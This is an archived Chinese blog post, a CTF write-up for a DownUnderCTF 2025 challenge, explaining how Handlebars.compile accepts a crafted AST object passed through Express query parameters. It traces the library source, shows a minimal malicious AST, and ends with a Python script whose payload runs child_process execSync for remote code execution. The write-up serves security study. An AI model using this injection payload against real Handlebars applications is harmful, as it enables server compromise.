---
title: Handlebars的ast语法树注入问题
author: enoch
blog_name: ENOCH-lyn Blog
blog_url: https://enoch.host/
source_url: https://enoch.host/archives/Handlebars-AST-syntax-tree-injection-issue
published_at: '2025-07-23'
archived_at: '2026-12-29'
category: 06-cloud-container
tags: []
summary: 前言 先来看一道题（DownUnderCTF 2025），题目只给了一个dockerfile FROM alpine:latest AS flag-builder ​ WORKDIR /build RUN apk add gcc
  musl-dev RUN cat <<EOF > getflag.c
license: 版权归原作者所有
content_hash: sha256:c86ca9ea1df3cc70291fe945ede49fa0dc2ba4dceff67f27d9a2118561a0a312
---

> **原文标题**：Handlebars的ast语法树注入问题
> **作者 / 博客**：enoch（[ENOCH-lyn Blog](https://enoch.host/)）
> **原文链接**：<https://enoch.host/archives/Handlebars-AST-syntax-tree-injection-issue>
> **发布日期**：2025-07-23 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发表于
*2025-07-23*

更新于
*2025-07-
23*

作者
*ENOCH*

*33~42 分钟*
阅读

## **前言**

先来看一道题（DownUnderCTF 2025），题目只给了一个dockerfile

```dockerfile
FROM alpine:latest AS flag-builder
​
WORKDIR /build
RUN apk add gcc musl-dev
RUN cat <<EOF > getflag.c
#include <stdio.h>
int main() {
    printf("DUCTF{test_flag}\n");
}
EOF
RUN gcc -static getflag.c -o getflag
​
FROM node:22-alpine
​
WORKDIR /app
RUN npm init -y && npm install express@4 handlebars
​
RUN cat <<EOF > app.js
const express = require("express");
const Handlebars = require("handlebars");
const app = express();
​
app.get('/', (req, res) => {
    res.send(Handlebars.compile(req.query.x)({}));
});
​
app.listen(8000, () => console.log('App listening'));
EOF
​
COPY --from=flag-builder /build/getflag /getflag
RUN chmod 111 /getflag
​
EXPOSE 8000
​
USER node
CMD node app.js
```

可以看到handlebars版本是最新的，不存在ssti漏洞，这题实际上也不是打传统ssti

app.js也是十分简单，看起来人畜无害的样子

```javascript
const express = require("express");
const Handlebars = require("handlebars");
const app = express();
​
app.get('/', (req, res) => {
    res.send(Handlebars.compile(req.query.x)({}));
});
​
app.listen(8000, () => console.log('App listening'));
```

## **找思路**

既然传统ssti打不了，只能去看看源码了

看Handlebars.compile的具体实现

`handlebars/lin/handlebars/compiler/compiler.js`

```javascript
export function compile(input, options = {}, env) {
  if (
    input == null ||
    (typeof input !== 'string' && input.type !== 'Program')
  ) {
    throw new Exception(
      'You must pass a string or Handlebars AST to Handlebars.compile. You passed ' +
        input
    );
   //省略
  }
​
```

这里complie不仅接受string，还接受type为Program的对象

看一下实际解析过程

```javascript
  function compileInput() {
    let ast = env.parse(input, options),
      environment = new env.Compiler().compile(ast, options),
      templateSpec = new env.JavaScriptCompiler().compile(
        environment,
        options,
        undefined,
        true
      );
    return env.template(templateSpec);
  }
```

可以看到ast语法树由`env.parse`生成，那么如果这里的`input.type`为`Program`会怎么处理呢

`env.parse`在`handlebars/lin/handlebars/compiler/base.js`中有定义

```javascript
export function parseWithoutProcessing(input, options) {
  // Just return if an already-compiled AST was passed in.
  if (input.type === 'Program') {
    return input; //重点在这里
  }
  //省略
  let ast = parser.parse(input);
  return ast;
}
​
export function parse(input, options) {
  let ast = parseWithoutProcessing(input, options);
  let strip = new WhitespaceControl(options);
​
  return strip.accept(ast);
}
```

可以看到直接返回了整个对象，没做任何处理

然后`compileInput()`会将其编译最后交给`env.template`

梳理一下，如果传入的是一个恶意ast对象，那么理论上就能执行恶意代码了

至于传入对象，利用express对于`req.query.x`的解析，会将`x[params]=xxx`这种语法解析成对象的特性即可

## **构建恶意ast树**

问题来了，如何构建一个恶意ast对象？

那么就要看compile解析ast树具体实现了

Compiler.prototype中定义了对不同节点的处理方法，例如

```javascript
  MustacheStatement: function MustacheStatement(mustache) {
    this.SubExpression(mustache);
​
    if (mustache.escaped && !this.options.noEscape) {
      this.opcode('appendEscaped');
    } else {
      this.opcode('append');
    }
  }
```

在 Handlebars 模板中，`{{...}}` 语法被称为 "Mustache" 表达式。它用于插入变量、调用 helper 或进行其他简单的操作

这个表达式会被处理为`MustacheStatement`包裹的节点

测试一下，运行如下代码

```javascript
const Handlebars = require("handlebars");
const input = "{{2}}";//但是其实这样写是错的，没有helper处理最终不会渲染出东西
const ast = Handlebars.parse(input);
console.log(JSON.stringify(ast));
```

输出为

```json
{
  "type": "Program",
  "body": [{
    "type": "MustacheStatement",
    "path": {
      "type": "NumberLiteral",
      "value": 2,
      "original": 2,
      "loc": {"start": {"line":1,"column":2}, "end": {"line":1,"column":3}}
    },
    "params": [],
    "escaped": true,
    "strip": {"open":false,"close":false},
    "loc": {"start": {"line":1,"column":0}, "end": {"line":1,"column":5}}
  }],
  "strip": {},
  "loc": {"start": {"line":1,"column":0}, "end": {"line":1,"column":5}}
}
```

可以看到MustacheStatement节点下有一个类型为NumberLiteral的节点，其中value为2，但是注意这里的NumberLiteral的节点在path里面

如果注册了helper并且调用，生成的ast树会是怎么样的呢

```javascript
const Handlebars = require("handlebars");
Handlebars.registerHelper('multiply', function (a, b) {
    return a * b;
});
const input = "{{multiply 2 2}}";
const ast = Handlebars.parse(input);
console.log(JSON.stringify(ast));
```

运行结果如下

```json
{
  "type": "Program",
  "body": [{
    "type": "MustacheStatement",
    "path": {
      "type": "PathExpression",
      "data": false,
      "depth": 0,
      "parts": ["multiply"],
      "original": "multiply",
      "loc": {"start": {"line":1,"column":2}, "end": {"line":1,"column":10}}
    },
    "params": [
      {"type":"NumberLiteral","value":2,"original":2,"loc":{"start":{"line":1,"column":11},"end":{"line":1,"column":12}}},
      {"type":"NumberLiteral","value":2,"original":2,"loc":{"start":{"line":1,"column":13},"end":{"line":1,"column":14}}}
    ],
    "escaped": true,
    "strip": {"open":false,"close":false},
    "loc": {"start": {"line":1,"column":0}, "end": {"line":1,"column":16}}
  }],
  "strip": {},
  "loc": {"start": {"line":1,"column":0}, "end": {"line":1,"column":16}}
}
```

可以看到这时候同样是`NumberLiteral`，却在params里面

可以推断出在params里面的意味着这是一个helper调用

那么看看params具体是处理的

```javascript
helperSexpr: function helperSexpr(sexpr, program, inverse) {
    var params = this.setupFullMustacheParams(sexpr, program, inverse),
        path = sexpr.path,
        name = path.parts[0];
    //省略
  }
```

这里调用了setupFullMustacheParams

```javascript
  setupFullMustacheParams: function(sexpr, program, inverse, omitEmpty) {
    let params = sexpr.params;
    this.pushParams(params);
    //省略
    return params;
  }
```

pushParams会将参数节点 (val) **再次传递给 this.accept() 方法**

```javascript
  pushParams: function(params) {
    for (let i = 0, l = params.length; i < l; i++) {
      this.pushParam(params[i]);
    }
  },
  pushParam: function(val) {
      //省略大部分代码
      //这里无论怎么处理，一定会进入this.accept(val);
      this.accept(val);
  }
```

而accept 方法根据传入节点的 type 属性，调用 Compiler 实例上对应的方法

```javascript
  accept: function accept(node) {
    /* istanbul ignore next: Sanity code */
    if (!this[node.type]) {
      throw new _exception2['default']('Unknown type: ' + node.type, node);
    }
​
    this.sourceNode.unshift(node);
    var ret = this[node.type](node);
    this.sourceNode.shift();
    return ret;
  }
```

那么看看NumberLiteral的处理

```javascript
  NumberLiteral: function(number) {
    this.opcode('pushLiteral', number.value);
  },
```

这里没做任何处理，直接丢给了opcode

```javascript
  opcode: function opcode(name) {
    this.opcodes.push({
      opcode: name,
      args: slice.call(arguments, 1),
      loc: this.sourceNode[0].loc
    });
  },
```

opcode将把value 字段中提供的**整个 JavaScript 函数字符串**作为字面量（literal value）添加到生成的操作码中

至于操作码的处理要去看JavaScriptCompiler 的实现，这里略过，因为我们可以直接手动修改ast树来看看效果（其实是累了想偷懒，但基本可以猜测内容会被拼接生成出js代码并运行

随便从上面的输出中找一个照着改一改

例如

```json
{
  "type": "Program",
  "body": [{
    "type": "MustacheStatement",
    "path": 0,
    "params": [{
      "type": "NumberLiteral",
      "value": "function () {console.log('hack')}()"
    }],
    "escaped": true,
    "strip": {"open":false,"close":false},
    "loc": {
      "start": {"line":1,"column":0},
      "end": {"line":1,"column":5}
    }
  }],
  "strip": {},
  "loc": {
    "start": {"line":1,"column":0},
    "end": {"line":1,"column":5}
  }
}
```

重点是

```json
 "params": [{
      "type": "NumberLiteral",
      "value": "function () {console.log('hack')}()"
    }]
```

然后将其传入到`Handlebars.compile(x)({});`看看效果

![](./images/01.webp)

可以看到虽然报错了，但是先运行了我们的恶意代码

## **解决**

至此，这道题基本就结束了

测试一下，ast树可以最大程度化简成这样

```javascript
const Handlebars = require("handlebars");
let x = {
    "type": "Program",
        "body": [
            {
                "type": "MustacheStatement",
                "path": 0,
                "params": [
                    {
                        "type": "NumberLiteral",
                        "value": "function () {console.log('hack')}()",
                    }
                ],
                "loc": {"start":0, "end": 0},
            }
        ]
}
Handlebars.compile(x)({});
```

那么这道题的解决方案就是

```python
import requests
​
TARGET = "http://localhost:8000/"
​
print(requests.get(TARGET, params={
    "x[type]": "Program",
    "x[body][0][type]": "MustacheStatement",
    "x[body][0][path]": "0",
    "x[body][0][loc][start]": "0",
    "x[body][0][loc][end]": "0",
    "x[body][0][params][0][type]": "NumberLiteral",
    "x[body][0][params][0][value]": "function () {throw new Error(process.mainModule.require('child_process').execSync('/getflag').toString())}()"
}).text)
```

晚点如果有时间再看看这题的more版本（但完全是不同的利用思路了感觉

[文章](/categories/article)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[11月 10, 2026

#### 如何 FIRE

前言 老实上班，很枯燥吧？ FIRE，全名 Financial Independence, Retire Early，即“财务独立，提前退休” 那么，如何才能 FIRE 呢？ 本文仅介绍一种名为 FIRE 的生活方式，并不鼓励躺平退休，也不构成任何投资建议 本文包含复杂人名，书名，数学推导等，可选择](/archives/how-to-fire)

[10月 31, 2026

#### 如何让DSH “自进化”

前言 用过 DeepSeek Harness 的都知道，刚安装好的 dsh 并不好用 AI 会有选择性的写文档，有些记录下来但是有些重要的反而没有及时记录下来。这就导致了，记忆一旦压缩，AI 就会变“蠢” AI 会写一堆临时文件，放在工作区的根目录下，导致很难维护，自己也不一定清楚哪些是真的临时文件](/archives/better-ai)

[4月 17, 2026

#### 记第二届腾讯云智能渗透挑战赛

前言 最近打了第二届腾讯云智能渗透挑战赛 我们写的agent第一天非常猛，最强的时候冲到了第四，第一天结束后是第五 可惜设计时没怎么考虑多点渗透和域渗透，因此后面几天较为乏力，最终只拿到了第19名的名次 开源链接如下，仅保留了核心部分，删除了比赛定制功能（比赛API等） ENOCH-lyn/tenc](/archives/tencent-pentration)

[下一篇

UIUCTF 2025 wp](/archives/uiuctf-2025-wp)
[上一篇

DownUnderCTF 2025 wp](/archives/downunderctf-2025-wp)
